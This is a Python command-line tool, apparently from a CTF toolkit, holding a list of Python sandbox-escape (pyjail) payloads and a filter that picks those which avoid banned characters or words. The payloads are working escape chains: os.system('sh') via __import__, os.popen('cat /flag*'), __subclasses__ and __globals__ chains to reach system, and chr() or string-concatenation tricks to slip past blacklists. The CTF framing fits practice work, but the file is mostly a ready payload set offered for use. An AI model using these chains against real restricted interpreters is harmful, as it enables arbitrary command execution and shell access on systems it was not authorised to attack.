#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""pyjail_hints.py — Python 沙箱逃逸（pyjail）速查 + 按禁用词过滤可用片段（CTFkit · Misc 原创 · 第 20 轮）

pyjail 题给了受限的 eval/exec，要找一条「不含禁用字符/禁用词」的链读 flag。
本工具内置常见片段（读文件、列目录、起子进程、无括号/无引号/无字母构造、mro/subclasses 链等）：
  --keyword 按关键词（read / open / subprocess / globals / chr / mro …）筛片段；
  --banned 给逗号分隔的禁用字符或单词（如 "_,.,import,open"），逐条检查片段是否含禁用项，只留下 usable 的并给出原因。
纯本地知识库（片段都是通用 Python 语法，不含任何利用目标），用来快速抄一条能过黑名单的链。

用法示例：
    python scripts/misc/pyjail_hints.py --keyword read --banned "import,open"
    python scripts/misc/pyjail_hints.py --list --json
"""
import argparse
import json
import sys

SNIPPETS = [
    {"id": "open_read", "title": "直接 open 读文件", "snippet": "print(open('flag.txt').read())", "tags": ["read", "open", "file"]},
    {"id": "os_listdir", "title": "__import__('os') 列目录/读文件", "snippet": "__import__('os').listdir('.'); print(open('flag').read())", "tags": ["read", "import", "listdir"]},
    {"id": "os_system", "title": "__import__('os').system 起 shell", "snippet": "__import__('os').system('sh')", "tags": ["subprocess", "system", "shell", "import"]},
    {"id": "os_popen", "title": "os.popen 执行命令读输出", "snippet": "print(__import__('os').popen('cat /flag*').read())", "tags": ["subprocess", "popen", "read"]},
    {"id": "subclasses", "title": "__subclasses__ 找 os._wrap_close", "snippet": "[x for x in ().__class__.__base__.__subclasses__() if x.__name__=='_wrap_close'][0].__init__.__globals__['system']('sh')", "tags": ["mro", "subclasses", "globals", "subprocess"]},
    {"id": "mro_globals", "title": "__mro__ 拿 __builtins__", "snippet": "().__class__.__mro__[1].__subclasses__()", "tags": ["mro", "subclasses"]},
    {"id": "globals_builtins", "title": "globals()['__builtins__'] 取回内置函数", "snippet": "globals()['__builtins__'].__dict__['open']('flag').read()", "tags": ["globals", "builtins", "open", "read"]},
    {"id": "chr_build", "title": "chr() 拼字符串绕引号/关键词", "snippet": "getattr(__builtins__, chr(111)+chr(112)+chr(101)+chr(110))('flag').read()", "tags": ["chr", "bypass", "read", "getattr"]},
    {"id": "no_brackets", "title": "无方括号取下标：__getitem__", "snippet": "().__class__.__mro__.__getitem__(1).__subclasses__()", "tags": ["bypass", "mro", "getitem", "no-brackets"]},
    {"id": "concat_str", "title": "字符串拼接绕禁用词", "snippet": "getattr(__import__('o'+'s'), 'sys'+'tem')('sh')", "tags": ["bypass", "concat", "subprocess"]},
    {"id": "eval_chain", "title": "eval 套娃（输入是表达式时）", "snippet": "eval(input())", "tags": ["eval", "input"]},
    {"id": "timeit_globals", "title": "timeit/help 模块的 __globals__ 找 os", "snippet": "import timeit; timeit.os.system('sh')", "tags": ["timeit", "globals", "subprocess"]},
    {"id": "class_init_globals", "title": "任意类 __init__.__globals__", "snippet": "(1).__class__.__base__.__subclasses__()[0].__init__.__globals__", "tags": ["globals", "subclasses"]},
]


def main():
    ap = argparse.ArgumentParser(description="pyjail 速查：按关键词筛常用片段，并按禁用字符/词过滤出可用片段",
                                 epilog="示例: pyjail_hints.py --keyword read --banned \"import,open\" --json")
    ap.add_argument("--keyword", default="", help="关键词（匹配 title/snippet/tags，不区分大小写；多个用逗号分隔，任一命中）")
    ap.add_argument("--banned", default="", help="禁用字符或词，逗号分隔（如 \"_,.,import,open\"）")
    ap.add_argument("--list", action="store_true", help="列出全部片段")
    ap.add_argument("--json", action="store_true")
    a = ap.parse_args()

    kws = [k.strip().lower() for k in a.keyword.split(",") if k.strip()]
    banned = [b for b in a.banned.split(",") if b != ""]
    entries = []
    for s in SNIPPETS:
        hay = (s["title"] + " " + s["snippet"] + " " + " ".join(s["tags"])).lower()
        if kws and not any(k in hay for k in kws):
            continue
        hits = [b for b in banned if b in s["snippet"]]
        entries.append({"id": s["id"], "title": s["title"], "snippet": s["snippet"], "tags": s["tags"],
                        "usable": not hits, "blocked_by": hits})
    if not entries and not a.list:
        log = ["[pyjail 速查] 关键词 %r 没匹配到片段；用 --list 看全部 %d 条" % (a.keyword, len(SNIPPETS))]
    else:
        log = ["[pyjail 速查] %d 条（可用 %d 条%s）" % (len(entries), sum(1 for e in entries if e["usable"]),
                                                  ("，禁用: " + ",".join(banned)) if banned else "")]
        for e in entries:
            mark = "✓" if e["usable"] else "✗"
            log.append("  %s %-22s %s" % (mark, e["title"], e["snippet"]))
            if e["blocked_by"]:
                log.append("      被禁用项挡住: %s" % ", ".join(e["blocked_by"]))
    payload = {"ok": True, "total": len(SNIPPETS), "count": len(entries),
               "usable_count": sum(1 for e in entries if e["usable"]), "entries": entries, "banned": banned}
    print(json.dumps(payload, ensure_ascii=False, indent=1) if a.json else "\n".join(log))
    return 0


if __name__ == "__main__":
    sys.exit(main())